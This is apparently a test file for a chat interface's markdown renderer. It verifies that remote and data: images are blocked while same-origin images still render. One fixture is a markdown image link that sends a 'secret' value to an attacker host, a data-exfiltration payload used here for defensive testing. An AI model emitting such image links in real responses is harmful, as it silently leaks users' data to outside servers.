import { afterEach, describe, expect, test } from "bun:test";
import { cleanup, render, waitFor } from "@testing-library/react";
import { SmoothStreamdown } from "@/components/chat/smooth-markdown";

afterEach(() => {
  cleanup();
});

describe("Markdown remote image policy", () => {
  test("blocks remote images by default", async () => {
    const { container } = render(
      <SmoothStreamdown streaming={false}>
        {"![leak](https://attacker.example/collect?d=secret)"}
      </SmoothStreamdown>,
    );
    await waitFor(() => {
      expect(container.textContent).toContain("Image blocked");
    });
    expect(
      container.querySelector('img[src*="attacker.example"]'),
    ).toBeNull();
  });

  test("blocks data: images by default", async () => {
    const { container } = render(
      <SmoothStreamdown streaming={false}>
        {"![inline](data:image/png;base64,AAAA)"}
      </SmoothStreamdown>,
    );
    await waitFor(() => {
      expect(container.textContent).toContain("Image blocked");
    });
    expect(container.querySelector('img[src^="data:"]')).toBeNull();
  });

  test("allows same-origin relative images", async () => {
    const { container } = render(
      <SmoothStreamdown streaming={false}>
        {"![attachment](/api/chat-files/abc)"}
      </SmoothStreamdown>,
    );
    await waitFor(() => {
      expect(
        container.querySelector('img[src="/api/chat-files/abc"]'),
      ).not.toBeNull();
    });
  });

  test("allows same-origin absolute images", async () => {
    const { container } = render(
      <SmoothStreamdown streaming={false}>
        {"![same](http://localhost/favicon-32.png)"}
      </SmoothStreamdown>,
    );
    await waitFor(() => {
      expect(
        container.querySelector(
          'img[src="http://localhost/favicon-32.png"]',
        ),
      ).not.toBeNull();
    });
    expect(container.textContent).not.toContain("Image blocked");
  });
});
